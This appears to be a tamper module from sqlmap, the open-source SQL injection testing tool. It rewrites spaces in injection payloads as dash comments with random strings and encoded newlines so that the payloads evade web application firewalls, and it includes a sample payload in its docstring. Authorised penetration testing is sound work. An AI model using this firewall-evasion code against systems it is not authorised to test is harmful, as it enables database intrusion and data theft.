#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import random
import string

from lib.core.common import splitOriginalValue
from lib.core.compat import xrange
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.LOW

def tamper(payload, **kwargs):
    """
    Replaces space character (' ') with a dash comment ('--') followed by a random string and a new line ('\n')

    Requirement:
        * Microsoft SQL Server
        * SQLite

    Notes:
        * Useful to bypass several web application firewalls
        * Used during the ZeroNights SQL injection challenge,
          https://web.archive.org/web/20131126024334/https://proton.onsec.ru/contest/

    >>> random.seed(0)
    >>> tamper('1 AND 9227=9227')
    '1--upgPydUzKpMX%0AAND--RcDKhIr%0A9227=9227'
    """

    prefix, payload = splitOriginalValue(payload)
    if prefix:
        return prefix + tamper(payload, **kwargs)

    retVal = ""

    if payload:
        quote, doublequote, firstspace = False, None, False

        for i in xrange(len(payload)):
            if firstspace and payload[i] == '\'' and not doublequote and (i == 0 or payload[i - 1] != '\\'):
                quote = not quote
            elif firstspace and payload[i] in (doublequote or "\"`[") and not quote and (i == 0 or payload[i - 1] != '\\'):
                doublequote = None if doublequote else payload[i].replace('[', ']')

            if not quote and not doublequote:
                if payload[i].isspace():
                    firstspace = True
                    randomStr = ''.join(random.choice(string.ascii_uppercase + string.ascii_lowercase) for _ in xrange(random.randint(6, 12)))
                    retVal += "--%s%%0A" % randomStr
                elif payload[i] == '#' or payload[i:i + 3] == '-- ':
                    retVal += payload[i:]
                    break
                else:
                    retVal += payload[i]
            else:
                retVal += payload[i]

    return retVal
